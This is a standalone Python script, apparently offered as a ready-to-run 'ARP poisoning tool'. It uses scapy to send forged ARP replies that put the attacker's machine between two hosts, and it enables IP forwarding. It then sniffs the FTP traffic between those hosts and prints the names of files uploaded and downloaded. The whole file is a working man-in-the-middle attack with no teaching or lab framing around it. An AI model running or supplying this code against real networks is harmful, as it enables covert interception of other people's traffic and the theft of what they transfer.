#!/usr/bin/env python3
import sys
import time
import signal
import argparse
from scapy.all import *
import re

def parse_arguments():
    parser = argparse.ArgumentParser(description='ARP poisoning tool')
    parser.add_argument('ip_src', help='Source IP address')
    parser.add_argument('mac_src', help='Source MAC address')
    parser.add_argument('ip_target', help='Target IP address')
    parser.add_argument('mac_target', help='Target MAC address')
    parser.add_argument('interface', help='Network interface to use')
    return parser.parse_args()

def validate_ip(ip):
    # Simple IPv4 validation
    pattern = r'^(\d{1,3}\.){3}\d{1,3}$'
    if not re.match(pattern, ip):
        return False
    
    # Check if each octet is between 0 and 255
    octets = ip.split('.')
    for octet in octets:
        if not 0 <= int(octet) <= 255:
            return False
    
    return True

def validate_mac(mac):
    # MAC address validation
    pattern = r'^([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})$'
    return bool(re.match(pattern, mac))

def restore_arp_tables(ip_src, mac_src, ip_target, mac_target, interface):
    print("\nRestoring ARP tables...")
    # Send ARP packets to restore the original ARP tables
    send(ARP(op=2, pdst=ip_src, psrc=ip_target, hwdst=mac_src, hwsrc=mac_target), count=5, iface=interface, verbose=0)
    send(ARP(op=2, pdst=ip_target, psrc=ip_src, hwdst=mac_target, hwsrc=mac_src), count=5, iface=interface, verbose=0)
    print("ARP tables restored. Exiting.")

def arp_poison(ip_src, mac_src, ip_target, mac_target, interface, attacker_mac):
    # Send ARP responses to both targets, poisoning their ARP tables
    send(ARP(op=2, pdst=ip_src, psrc=ip_target, hwdst=mac_src, hwsrc=attacker_mac), iface=interface, verbose=0)
    send(ARP(op=2, pdst=ip_target, psrc=ip_src, hwdst=mac_target, hwsrc=attacker_mac), iface=interface, verbose=0)

def packet_callback(packet):
    # Check if the packet contains FTP data
    if packet.haslayer(TCP) and (packet[TCP].dport == 21 or packet[TCP].sport == 21):
        if packet.haslayer(Raw):
            payload = packet[Raw].load.decode('utf-8', errors='ignore')
            
            # Look for FTP file operations (STOR, RETR)
            if 'STOR ' in payload:
                filename = payload.split('STOR ')[1].strip()
                print(f"File upload detected: {filename}")
            elif 'RETR ' in payload:
                filename = payload.split('RETR ')[1].strip()
                print(f"File download detected: {filename}")

def main():
    args = parse_arguments()
    
    # Validate IP addresses
    if not validate_ip(args.ip_src) or not validate_ip(args.ip_target):
        print("Error: Invalid IP address format")
        sys.exit(1)
    
    # Validate MAC addresses
    if not validate_mac(args.mac_src) or not validate_mac(args.mac_target):
        print("Error: Invalid MAC address format")
        sys.exit(1)
        
    # Get attacker's MAC address
    attacker_mac = get_if_hwaddr(args.interface)
    
    print(f"Source: {args.ip_src} ({args.mac_src})")
    print(f"Target: {args.ip_target} ({args.mac_target})")
    print(f"Your MAC address: {attacker_mac}")
    
    # Set up signal handler for graceful exit
    def signal_handler(sig, frame):
        restore_arp_tables(args.ip_src, args.mac_src, args.ip_target, args.mac_target, args.interface)
        sys.exit(0)
    
    signal.signal(signal.SIGINT, signal_handler)
    
    # Start ARP poisoning
    print("Starting ARP poisoning attack... (Press Ctrl+C to stop)")
    
    # Set up packet sniffer
    print("Setting up packet sniffer for FTP traffic...")
    
    # Enable IP forwarding
    print("Enabling IP forwarding...")
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    
    # Start the attack and sniffing loop
    try:
        while True:
            # Poison ARP tables
            arp_poison(args.ip_src, args.mac_src, args.ip_target, args.mac_target, args.interface, attacker_mac)
            
            # Sniff packets for a short time
            sniff(iface=args.interface, prn=packet_callback, filter=f"host {args.ip_src} and host {args.ip_target} and tcp port 21", store=0, timeout=1)
            
            # Re-poison every second to maintain the attack
            time.sleep(1)
    except Exception as e:
        print(f"Error: {e}")
        restore_arp_tables(args.ip_src, args.mac_src, args.ip_target, args.mac_target, args.interface)
        # Disable IP forwarding
        os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")
        sys.exit(1)

if __name__ == "__main__":
    main()
